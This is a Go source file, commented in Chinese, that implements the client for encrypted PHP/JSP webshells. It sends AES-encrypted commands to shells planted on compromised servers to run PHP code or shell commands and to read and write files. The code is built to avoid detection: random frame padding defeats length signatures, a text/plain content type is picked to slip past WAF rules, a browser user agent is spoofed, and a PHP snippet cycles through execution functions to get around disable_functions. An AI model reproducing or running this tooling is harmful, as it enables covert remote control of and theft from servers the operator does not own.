// Package enc 是加密马的配套驱动：与 shellgen 生成的 phpenc/jspenc 马通信。
//
// 协议（与马体约定，请求/响应同构）：
//
//	POST body = base64( nonce || ciphertext || tag )      —— 裸 body，不走表单字段
//	明文帧    = padLen(1B) || 随机填充(padLen) || JSON
//	请求 JSON = {"op":"exec","code":"<base64 PHP 代码>"} / {"op":"probe","s":"<随机串>"}
//	响应 JSON = {"ok":bool,"out":"<base64>","err":"...","mode":"gcm|cbc"}
//
// 为什么 exec 传 PHP 代码而不是 shell 命令：eval 是唯一在所有 disable_functions
// 组合下都可能可用的原语（system/exec/shell_exec 都可能被禁，eval 不是函数）。
// 代码段里再按目标能力降级选执行函数——降级逻辑在马体侧，驱动只负责送代码。
//
// 模式协商：马体按目标 openssl 能力自选 gcm 或 cbc，驱动不知道对方选了哪个。
// 策略是先用 gcm 发 probe，解密失败换 cbc 重试，成功后记住。
package enc

import (
	"bytes"
	"context"
	"crypto/aes"
	"crypto/cipher"
	"crypto/hmac"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"
)

// Client 是一条加密马通道。
type Client struct {
	URL    string
	KeyB64 string
	HTTP   *http.Client
	Mode   string // "" = 未协商；"gcm" / "cbc"
	UA     string
	Lang   string // "php"（默认）/ "jsp"；决定 op=exec 的 code 语义
	// CType 是请求体 MIME。留空用 text/plain：application/octet-stream
	// 是上传类 WAF 规则的高频命中特征，而 text/plain 在日志上报、埋点接口里
	// 到处都是，马读的是 php://input 裸 body，不依赖 MIME 解析。
	CType string
}

// isJSP 报告当前通道是不是 JSP 马。JSP 的 op=exec 把 code 当 shell 命令
// 直接交给 ProcessBuilder，不经过任何 eval，所以驱动侧不能复用 PHP 的执行片段。
func (c *Client) isJSP() bool {
	return strings.EqualFold(strings.TrimSpace(c.Lang), "jsp")
}

func (c *Client) key() ([]byte, error) {
	k, err := base64.StdEncoding.DecodeString(strings.TrimSpace(c.KeyB64))
	if err != nil {
		return nil, fmt.Errorf("密钥不是合法 base64: %w", err)
	}
	if len(k) != 32 {
		return nil, fmt.Errorf("密钥长度应为 32 字节，实际 %d", len(k))
	}
	return k, nil
}

func (c *Client) httpClient() *http.Client {
	if c.HTTP != nil {
		return c.HTTP
	}
	return &http.Client{Timeout: 60 * time.Second}
}

func (c *Client) userAgent() string {
	if c.UA != "" {
		return c.UA
	}
	return "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
}

func (c *Client) contentType() string {
	if c.CType != "" {
		return c.CType
	}
	return "text/plain; charset=UTF-8"
}

// frame 组明文帧：长度字节 + 随机填充 + 载荷。填充长度每帧独立，杀长度签名。
func frame(payload []byte) ([]byte, error) {
	var nb [1]byte
	if _, err := rand.Read(nb[:]); err != nil {
		return nil, err
	}
	n := int(nb[0]) % 65 // 0..64
	out := make([]byte, 0, 1+n+len(payload))
	out = append(out, byte(n))
	if n > 0 {
		pad := make([]byte, n)
		if _, err := rand.Read(pad); err != nil {
			return nil, err
		}
		out = append(out, pad...)
	}
	out = append(out, payload...)
	return out, nil
}

func unframe(b []byte) ([]byte, error) {
	if len(b) < 1 {
		return nil, errors.New("帧为空")
	}
	n := int(b[0])
	if len(b) < 1+n {
		return nil, errors.New("帧长度字段越界")
	}
	return b[1+n:], nil
}

// sealGCM 输出 base64(iv12 || ct || tag16)。
func sealGCM(key, plain []byte) (string, error) {
	block, err := aes.NewCipher(key)
	if err != nil {
		return "", err
	}
	g, err := cipher.NewGCM(block)
	if err != nil {
		return "", err
	}
	iv := make([]byte, g.NonceSize())
	if _, err := rand.Read(iv); err != nil {
		return "", err
	}
	sealed := g.Seal(nil, iv, plain, nil) // ct||tag
	return base64.StdEncoding.EncodeToString(append(iv, sealed...)), nil
}

func openGCM(key []byte, b64 string) ([]byte, error) {
	raw, err := base64.StdEncoding.DecodeString(strings.TrimSpace(b64))
	if err != nil {
		return nil, err
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	g, err := cipher.NewGCM(block)
	if err != nil {
		return nil, err
	}
	ns := g.NonceSize()
	if len(raw) < ns+g.Overhead() {
		return nil, errors.New("GCM 密文过短")
	}
	iv, sealed := raw[:ns], raw[ns:]
	return g.Open(nil, iv, sealed, nil)
}

// sealCBC 输出 base64(iv16 || ct || mac32)，encrypt-then-MAC。
func sealCBC(key, plain []byte) (string, error) {
	ke := sha256.Sum256(append(append([]byte{}, key...), []byte("pojun-enc-v1")...))
	km := sha256.Sum256(append(append([]byte{}, key...), []byte("pojun-mac-v1")...))
	block, err := aes.NewCipher(ke[:])
	if err != nil {
		return "", err
	}
	pad := aes.BlockSize - len(plain)%aes.BlockSize
	pt := append(append([]byte{}, plain...), bytes.Repeat([]byte{byte(pad)}, pad)...)
	iv := make([]byte, aes.BlockSize)
	if _, err := rand.Read(iv); err != nil {
		return "", err
	}
	ct := make([]byte, len(pt))
	cipher.NewCBCEncrypter(block, iv).CryptBlocks(ct, pt)
	h := hmac.New(sha256.New, km[:])
	h.Write(iv)
	h.Write(ct)
	mac := h.Sum(nil)
	return base64.StdEncoding.EncodeToString(append(append(iv, ct...), mac...)), nil
}

func openCBC(key []byte, b64 string) ([]byte, error) {
	raw, err := base64.StdEncoding.DecodeString(strings.TrimSpace(b64))
	if err != nil {
		return nil, err
	}
	if len(raw) < aes.BlockSize+32 {
		return nil, errors.New("CBC 密文过短")
	}
	iv := raw[:aes.BlockSize]
	ct := raw[aes.BlockSize : len(raw)-32]
	mac := raw[len(raw)-32:]
	km := sha256.Sum256(append(append([]byte{}, key...), []byte("pojun-mac-v1")...))
	h := hmac.New(sha256.New, km[:])
	h.Write(iv)
	h.Write(ct)
	if !hmac.Equal(mac, h.Sum(nil)) {
		return nil, errors.New("CBC MAC 校验失败")
	}
	ke := sha256.Sum256(append(append([]byte{}, key...), []byte("pojun-enc-v1")...))
	block, err := aes.NewCipher(ke[:])
	if err != nil {
		return nil, err
	}
	if len(ct)%aes.BlockSize != 0 {
		return nil, errors.New("CBC 密文长度非块对齐")
	}
	pt := make([]byte, len(ct))
	cipher.NewCBCDecrypter(block, iv).CryptBlocks(pt, ct)
	if len(pt) == 0 {
		return nil, errors.New("CBC 明文为空")
	}
	pad := int(pt[len(pt)-1])
	if pad <= 0 || pad > aes.BlockSize || pad > len(pt) {
		return nil, errors.New("CBC padding 非法")
	}
	return pt[:len(pt)-pad], nil
}

func (c *Client) seal(plain []byte) (string, error) {
	k, err := c.key()
	if err != nil {
		return "", err
	}
	if c.Mode == "cbc" {
		return sealCBC(k, plain)
	}
	return sealGCM(k, plain)
}

func (c *Client) open(body string) ([]byte, error) {
	k, err := c.key()
	if err != nil {
		return nil, err
	}
	if c.Mode == "cbc" {
		return openCBC(k, body)
	}
	return openGCM(k, body)
}

type respFrame struct {
	OK   bool   `json:"ok"`
	Out  string `json:"out"`
	Err  string `json:"err"`
	Mode string `json:"mode"`
}

// roundTrip 发一帧并解析响应。mode="" 时按 gcm→cbc 自动协商。
// 每个模式的失败原因都保留：只说最后一个会让「gcm 解密失败但 cbc MAC 也不对」
// 这种双挂场景退化成一条无法定位的信息。
func (c *Client) roundTrip(ctx context.Context, reqJSON []byte) (*respFrame, error) {
	modes := []string{c.Mode}
	if c.Mode == "" {
		modes = []string{"gcm", "cbc"}
	}
	var errs []string
	for _, m := range modes {
		c.Mode = m
		fr, err := frame(reqJSON)
		if err != nil {
			return nil, err
		}
		body, err := c.seal(fr)
		if err != nil {
			return nil, err
		}
		hreq, err := http.NewRequestWithContext(ctx, "POST", c.URL, strings.NewReader(body))
		if err != nil {
			return nil, err
		}
		hreq.Header.Set("Content-Type", c.contentType())
		hreq.Header.Set("User-Agent", c.userAgent())
		resp, err := c.httpClient().Do(hreq)
		if err != nil {
			errs = append(errs, fmt.Sprintf("%s 请求失败: %v", m, err))
			c.Mode = ""
			continue
		}
		raw, _ := io.ReadAll(io.LimitReader(resp.Body, 8<<20))
		resp.Body.Close()
		if resp.StatusCode < 200 || resp.StatusCode >= 400 {
			errs = append(errs, fmt.Sprintf("%s HTTP %d，响应前 200 字节: %s", m, resp.StatusCode, head(string(raw), 200)))
			c.Mode = ""
			continue
		}
		pt, err := c.open(string(raw))
		if err != nil {
			errs = append(errs, fmt.Sprintf("%s 解密失败: %v（响应 %d 字节，前 120: %s）",
				m, err, len(raw), head(strings.TrimSpace(string(raw)), 120)))
			c.Mode = ""
			continue
		}
		payload, err := unframe(pt)
		if err != nil {
			errs = append(errs, fmt.Sprintf("%s 去帧失败: %v", m, err))
			c.Mode = ""
			continue
		}
		var rf respFrame
		if err := json.Unmarshal(payload, &rf); err != nil {
			errs = append(errs, fmt.Sprintf("%s 响应 JSON 解析失败: %v；明文 %s", m, err, head(string(payload), 200)))
			c.Mode = ""
			continue
		}
		if rf.Mode != "" {
			c.Mode = rf.Mode
		}
		return &rf, nil
	}
	return nil, fmt.Errorf("全部模式失败 → %s", strings.Join(errs, " | "))
}

func head(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n]
}

// Probe 校验密钥与通道。返回实际协商到的模式。
func (c *Client) Probe(ctx context.Context) (string, error) {
	var nb [8]byte
	if _, err := rand.Read(nb[:]); err != nil {
		return "", err
	}
	token := fmt.Sprintf("p%x", nb)
	req, _ := json.Marshal(map[string]string{"op": "probe", "s": token})
	rf, err := c.roundTrip(ctx, req)
	if err != nil {
		return "", err
	}
	if !rf.OK {
		return "", fmt.Errorf("马返回失败: %s", rf.Err)
	}
	if rf.Out != token {
		return "", errors.New("探针回显不匹配：密钥对但马体行为异常")
	}
	return c.Mode, nil
}

// RunPHP 执行一段 PHP 代码，返回原始输出（base64 解码后）。
// 仅 PHP 马可用；JSP 马的 exec 是 sh -c，没有 eval 语义，传 PHP 代码会把
// 代码当 shell 命令跑，必须显式拒绝而不是静默产生乱七八糟的行为。
func (c *Client) RunPHP(ctx context.Context, code string) ([]byte, error) {
	if c.isJSP() {
		return nil, errors.New("JSP 通道没有 eval 语义，只能用 RunShell / ReadFile / WriteFile")
	}
	req, _ := json.Marshal(map[string]string{
		"op":   "exec",
		"code": base64.StdEncoding.EncodeToString([]byte(code)),
	})
	rf, err := c.roundTrip(ctx, req)
	if err != nil {
		return nil, err
	}
	if !rf.OK {
		return nil, fmt.Errorf("执行失败: %s", rf.Err)
	}
	return base64.StdEncoding.DecodeString(rf.Out)
}

// phpExecSnippet 生成「按能力降级选执行函数」的 PHP 代码。
// 顺序刻意从最通用到最受限：system → shell_exec → exec → passthru → popen → proc_open。
// 全被禁时回显禁用清单，让驱动能报准确原因（而不是空输出）。
const phpExecSnippet = `$__c=base64_decode(%q);$__o='';$__ok=false;
if(function_exists('system')){ob_start();@system($__c);$__o=ob_get_clean();$__ok=true;}
elseif(function_exists('shell_exec')){$__o=(string)@shell_exec($__c);$__ok=true;}
elseif(function_exists('exec')){$__l=array();@exec($__c,$__l);$__o=implode("\n",$__l);$__ok=true;}
elseif(function_exists('passthru')){ob_start();@passthru($__c);$__o=ob_get_clean();$__ok=true;}
elseif(function_exists('popen')){$__h=@popen($__c,'r');if($__h){while(!feof($__h)){$__o.=fread($__h,4096);}@pclose($__h);$__ok=true;}}
elseif(function_exists('proc_open')){$__d=array(1=>array('pipe','w'),2=>array('pipe','w'));$__p=@proc_open($__c,$__d,$__pi);if(is_resource($__p)){$__o=stream_get_contents($__pi[1]).stream_get_contents($__pi[2]);@proc_close($__p);$__ok=true;}}
if(!$__ok){echo 'POJUN_NOEXEC';}
echo $__o;`

// RunShell 执行 shell 命令，返回清洗后的 stdout。
// 内部用 base64 传命令，彻底避开引号与转义地狱；外层加哨兵剥离噪声。
func (c *Client) RunShell(ctx context.Context, cmd string) (string, error) {
	var lb [6]byte
	if _, err := rand.Read(lb[:]); err != nil {
		return "", err
	}
	start := fmt.Sprintf("pojun%x", lb)
	end := fmt.Sprintf("pojun%x", lb[1:])
	b64cmd := base64.StdEncoding.EncodeToString([]byte(cmd))

	if c.isJSP() {
		// JSP 的 op=exec 直接 ProcessBuilder("/bin/sh","-c",code)，
		// 哨兵必须拼进命令体本身，而不是另起一段 PHP。
		//
		// 必须用换行分隔而不是 `;`：命令若以 # 开头（注释、某些 payload 的
		// 首行），`echo START; # xxx; echo END` 会把结尾哨兵一起注释掉，
		// 表现为「命令明明执行了但哨兵永远不命中」。换行只让 # 影响它自己
		// 那一行，结尾哨兵独立成行。
		wrapped := fmt.Sprintf("echo '%s'\n%s\necho '%s'", start, cmd, end)
		req, _ := json.Marshal(map[string]string{
			"op":   "exec",
			"code": base64.StdEncoding.EncodeToString([]byte(wrapped)),
		})
		rf, err := c.roundTrip(ctx, req)
		if err != nil {
			return "", err
		}
		if !rf.OK {
			return "", fmt.Errorf("执行失败: %s", rf.Err)
		}
		raw, err := base64.StdEncoding.DecodeString(rf.Out)
		if err != nil {
			return "", fmt.Errorf("输出不是合法 base64: %w", err)
		}
		return stripSentinel(string(raw), start, end)
	}

	snippet := fmt.Sprintf(phpExecSnippet, b64cmd)
	code := fmt.Sprintf("echo '%s';\n%s\necho '%s';", start, snippet, end)
	raw, err := c.RunPHP(ctx, code)
	if err != nil {
		return "", err
	}
	s := string(raw)
	if strings.Contains(s, "POJUN_NOEXEC") {
		return "", errors.New("目标禁用了全部命令执行函数（system/shell_exec/exec/passthru/popen/proc_open），只能走 op=read/write 原生通道")
	}
	return stripSentinel(s, start, end)
}

// stripSentinel 从原始输出里截出两段标记之间的内容，并判断标记是否成对出现。
// 标记缺失说明马执行了但输出被改写（WAF 注入提示页、假回显），不能当命令结果用。
func stripSentinel(s, start, end string) (string, error) {
	i := strings.Index(s, start)
	if i < 0 {
		return "", fmt.Errorf("哨兵未命中：马执行了但输出异常，原始前 200 字节: %s", head(s, 200))
	}
	rest := s[i+len(start):]
	j := strings.Index(rest, end)
	if j < 0 {
		return "", fmt.Errorf("哨兵结束标记丢失（命令可能超时或被截断），原始前 200 字节: %s", head(rest, 200))
	}
	return strings.TrimSpace(rest[:j]), nil
}

// ReadFile 走原生 op=read（整文件，上限 8MB）。
func (c *Client) ReadFile(ctx context.Context, path string) ([]byte, error) {
	req, _ := json.Marshal(map[string]string{
		"op":   "read",
		"path": base64.StdEncoding.EncodeToString([]byte(path)),
	})
	rf, err := c.roundTrip(ctx, req)
	if err != nil {
		return nil, err
	}
	if !rf.OK {
		return nil, fmt.Errorf("读取失败: %s", rf.Err)
	}
	return base64.StdEncoding.DecodeString(rf.Out)
}

// WriteFile 走原生 op=write。
func (c *Client) WriteFile(ctx context.Context, path string, data []byte, appendMode bool) error {
	app := "0"
	if appendMode {
		app = "1"
	}
	req, _ := json.Marshal(map[string]string{
		"op":   "write",
		"path": base64.StdEncoding.EncodeToString([]byte(path)),
		"data": base64.StdEncoding.EncodeToString(data),
		"app":  app,
	})
	rf, err := c.roundTrip(ctx, req)
	if err != nil {
		return err
	}
	if !rf.OK {
		return fmt.Errorf("写入失败: %s", rf.Err)
	}
	return nil
}
